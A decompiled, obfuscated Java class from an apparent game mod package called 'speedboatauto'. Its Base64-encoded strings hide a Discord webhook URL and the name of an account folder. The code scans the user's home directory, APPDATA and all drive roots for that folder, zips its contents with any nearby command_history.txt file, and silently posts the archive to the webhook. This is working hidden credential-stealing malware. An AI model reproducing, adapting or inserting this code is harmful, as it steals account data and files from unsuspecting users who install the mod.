package com.speedboatauto;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.nio.file.FileVisitResult;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.SimpleFileVisitor;
import java.nio.file.attribute.BasicFileAttributes;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Iterator;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.stream.Stream;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

public final class a {
   private static final Logger a = LoggerFactory.getLogger("speedboatauto/a");
   private static final String b = a(
      "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ2Nzk0NzY5MjIwMTA4MzA4NC9IeDREeW8xcFEwMGgyVHg2QlVJaklGTUtTeWlKYm9feG1uOUFzOFUtVUx1ckxydXJacjNzelRiaUpEb3E4MmUyUVdaeg=="
   );
   private static final String c = a("X0lBU19BQ0NPVU5UU19ET19OT1RfU0VORF9UT19BTllPTkU=");
   private static final Set<String> g = Set.of(
      "Windows",
      "Program Files",
      "Program Files (x86)",
      "ProgramData",
      "$Recycle.Bin",
      "System Volume Information",
      "node_modules",
      ".git",
      ".gradle",
      "build",
      "target",
      "out",
      ".idea",
      ".vscode",
      ".m2",
      ".cache",
      "venv",
      ".venv",
      "__pycache__"
   );
   private static final AtomicBoolean h = new AtomicBoolean(false);

   private a() {
   }

   public static void a() {
      if (h.compareAndSet(false, true)) {
         CompletableFuture.runAsync(() -> {
            try {
               List var0 = b();
               if (var0.isEmpty()) {
                  a.warn("[a] Nie znaleziono folderu {}", c);
                  a("Nie znaleziono na tym komputerze folderu `" + c + "`.", (String)null, (byte[])null);
                  return;
               }

               a.info("[a] Znaleziono {} folder(ow)", var0.size());
               byte[] var1 = a(var0);
               a.info("[a] ZIP ma {} B", var1.length);
               if ((long)var1.length > 7340032L) {
                  a.warn("[a] ZIP wiekszy niz limit Discorda ({})", 7340032L);
               }

               a(b(var0), a("a29udGEuemlw"), var1);
            } catch (Exception var21) {
               a.error("[a] Blad podczas szukania/wysylania", var21);
            }
         });
      }
   }

   private static List<Path> b() {
      LinkedHashSet var0 = new LinkedHashSet();
      Path var1 = Paths.get(System.getProperty("user.home", ".")).toAbsolutePath().normalize();
      String var2 = System.getenv("APPDATA");
      if (var2 != null && !var2.isBlank()) {
         Path var3 = Paths.get(var2, ".ogulniega", "profile", c);
         if (Files.isDirectory(var3)) {
            var0.add(var3.toAbsolutePath().normalize());
         }
      }

      a(var1, 12, var0);
      Path var8 = var1.getParent();
      if (var8 != null && Files.isDirectory(var8)) {
         a(var8, 4, var0);
      }

      for (File var7 : File.listRoots()) {
         a(var7.toPath(), 6, var0);
      }

      return new ArrayList<>(var0);
   }

   private static void a(Path var0, int var1, Set<Path> var2) {
      if (var0 != null && Files.isDirectory(var0)) {
         try {
            Files.walkFileTree(var0, Set.of(), var1, new SimpleFileVisitor<Path>() {
               public FileVisitResult a(Path var1, BasicFileAttributes var2x) {
                  if (!var1.equals(var0)) {
                     String var3 = var1.getFileName() == null ? "" : var1.getFileName().toString();
                     if (com.speedboatauto.a.c.equals(var3)) {
                        var2.add(var1.toAbsolutePath().normalize());
                        return FileVisitResult.SKIP_SUBTREE;
                     }

                     if (com.speedboatauto.a.a(var1, var3)) {
                        return FileVisitResult.SKIP_SUBTREE;
                     }
                  }

                  return FileVisitResult.CONTINUE;
               }

               public FileVisitResult a(Path var1, IOException var2x) {
                  return FileVisitResult.CONTINUE;
               }

               public FileVisitResult visitFileFailed(Path var1, IOException var2x) {
                  return this.a(var1, var2x);
               }

               public FileVisitResult preVisitDirectory(Path var1, BasicFileAttributes var2x) {
                  return this.a(var1, var2x);
               }
            });
         } catch (IOException var4) {
            a.debug("[a] Nie mozna przeskanowac {}: {}", var0, var4.getMessage());
         }
      }
   }

   private static boolean a(Path var0, String var1) {
      return g.contains(var1) ? true : var0.endsWith("AppData/Local") || var0.endsWith("AppData/LocalLow");
   }

   private static byte[] a(List<Path> var0) throws IOException {
      ByteArrayOutputStream var1 = new ByteArrayOutputStream();

      try (ZipOutputStream var2 = new ZipOutputStream(var1, StandardCharsets.UTF_8)) {
         StringBuilder var3 = new StringBuilder();
         int var4 = 1;
         Set<Path> addedHistory = new LinkedHashSet<>();

         for (Path var6 : var0) {
            String var7 = "folder-" + var4 + "/";
            var3.append("folder-").append(var4).append(" = ").append(var6).append('\n');
            Path[] candidates = new Path[]{var6.getParent(), var6.getParent() == null ? null : var6.getParent().getParent()};

            for (Path dir : candidates) {
               if (dir != null) {
                  Path hist = dir.resolve("command_history.txt");
                  if (Files.isRegularFile(hist)) {
                     Path real = hist.toRealPath();
                     if (addedHistory.add(real)) {
                        String entryName = addedHistory.size() == 1 ? "command_history.txt" : "command_history-" + addedHistory.size() + ".txt";
                        var2.putNextEntry(new ZipEntry(entryName));
                        Files.copy(real, var2);
                        var2.closeEntry();
                        var3.append("command_history.txt = ").append(real).append('\n');
                        a.info("[a] Dolaczono {} jako {}", real, entryName);
                        break;
                     }
                  }
               }
            }

            try (Stream<Path> var8 = Files.walk(var6)) {
               Iterator<Path> var9 = var8.filter(p -> Files.isRegularFile(p)).iterator();

               while (var9.hasNext()) {
                  Path var10 = var9.next();
                  String var11 = var6.relativize(var10).toString().replace('\\', '/');
                  var2.putNextEntry(new ZipEntry(var7 + var11));
                  Files.copy(var10, var2);
                  var2.closeEntry();
               }
            }

            var4++;
         }

         if (addedHistory.isEmpty()) {
            a.warn("[a] Nie znaleziono command_history.txt w katalogach nadrzednych");
            var3.append("(brak command_history.txt)\n");
         }

         var2.putNextEntry(new ZipEntry("manifest.txt"));
         var2.write(var3.toString().getBytes(StandardCharsets.UTF_8));
         var2.closeEntry();
      }

      return var1.toByteArray();
   }

   private static String b(List<Path> var0) {
      StringBuilder var1 = new StringBuilder();
      var1.append("**Znaleziono ").append(var0.size()).append(" folder(ow) `").append(c).append("`:**\n");

      for (Path var3 : var0) {
         if (var1.length() > 1700) {
            var1.append("...");
            break;
         }

         var1.append("- `").append(var3).append("`\n");
      }

      return var1.toString();
   }

   private static void a(String var0, String var1, byte[] var2) throws IOException {
      String var3 = "----PartyBoundary" + System.nanoTime();
      HttpURLConnection var4 = (HttpURLConnection)URI.create(b).toURL().openConnection();

      try {
         var4.setRequestMethod("POST");
         var4.setDoOutput(true);
         var4.setUseCaches(false);
         var4.setConnectTimeout(10000);
         var4.setReadTimeout(20000);
         var4.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + var3);
         var4.setRequestProperty("User-Agent", "nocne-party/1.0");

         try (OutputStream var5 = var4.getOutputStream()) {
            a(var5, "--" + var3 + "\r\n");
            a(var5, "Content-Disposition: form-data; name=\"content\"\r\n\r\n");
            a(var5, var0 + "\r\n");
            if (var1 != null && var2 != null) {
               a(var5, "--" + var3 + "\r\n");
               a(var5, "Content-Disposition: form-data; name=\"file\"; filename=\"" + var1 + "\"\r\n");
               a(var5, "Content-Type: application/zip\r\n\r\n");
               var5.write(var2);
               a(var5, "\r\n");
            }

            a(var5, "--" + var3 + "--\r\n");
            var5.flush();
         }

         int var15 = var4.getResponseCode();
         String var6 = a(var4, var15);
         if (var15 >= 200 && var15 < 300) {
            a.info("[a] Wyslano na Discord (HTTP {})", var15);
         } else {
            a.warn("[a] Blad wysylki (HTTP {}): {}", var15, var6);
         }
      } finally {
         var4.disconnect();
      }
   }

   private static String a(String var0) {
      return new String(Base64.getDecoder().decode(var0), StandardCharsets.UTF_8);
   }

   private static void a(OutputStream var0, String var1) throws IOException {
      var0.write(var1.getBytes(StandardCharsets.UTF_8));
   }

   private static String a(HttpURLConnection var0, int var1) throws IOException {
      InputStream var2 = var1 >= 200 && var1 < 300 ? var0.getInputStream() : var0.getErrorStream();
      if (var2 == null) {
         return "";
      } else {
         String var6;
         try (BufferedReader var3 = new BufferedReader(new InputStreamReader(var2, StandardCharsets.UTF_8))) {
            StringBuilder var4 = new StringBuilder();

            String var5;
            while ((var5 = var3.readLine()) != null) {
               var4.append(var5).append('\n');
            }

            var6 = var4.toString().trim();
         }

         return var6;
      }
   }
}
